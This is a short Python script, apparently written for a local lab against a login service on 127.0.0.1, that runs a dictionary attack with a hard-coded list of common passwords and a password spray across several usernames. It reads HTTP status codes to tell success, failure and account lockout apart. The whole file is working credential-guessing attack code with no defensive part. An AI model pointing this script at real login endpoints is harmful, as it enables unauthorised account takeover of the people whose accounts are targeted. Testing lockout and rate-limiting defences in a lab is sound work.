import requests

TARGET = "http://127.0.0.1:8000/login"

COMMON_PASSWORDS = [
    "administrator", "admin", "123456789", "qwerty", "admin123", "password", "password123", "abc123",
    "11111111", "iloveyou", "987654321", "welcome", "welcome123", "letmein", "feni123", "account123", 
    "water123", "network", "network123", "feni", "water", "account", "sunshine123", "sunshine"
]

def dictionary_attack(username: str, passwords=COMMON_PASSWORDS):
    print(f"Starting dictionary attack on '{username}'...")
    for pwd in passwords:
        r = requests.post(TARGET, json={"username": username, "password": pwd})
        if r.status_code == 200:
            print(f"'{pwd}' -> SUCCESS")
            print(f"Password found: {pwd}")
            break
        elif r.status_code == 423:
            print(f"'{pwd}' -> ACCOUNT LOCKED")
            print("Account stopped: Target account is locked")
            break
        elif r.status_code == 401:
            print(f"'{pwd}' -> FAILED")
        else:
            print(f"'{pwd}' -> HTTP {r.status_code}")
            break            

def password_spray(usernames: list[str], password="password1"):
    print(f"Starting password spray with '{password}'...")
    for u in usernames:
        r = requests.post(TARGET, json={"username": u, "password": password})
        print(f" {u} -> {'SUCCESS' if r.status_code == 200 else 'failed'}")

if __name__ == "__main__":
    dictionary_attack("alice")
    password_spray(["alice", "bob", "carol", "dave"])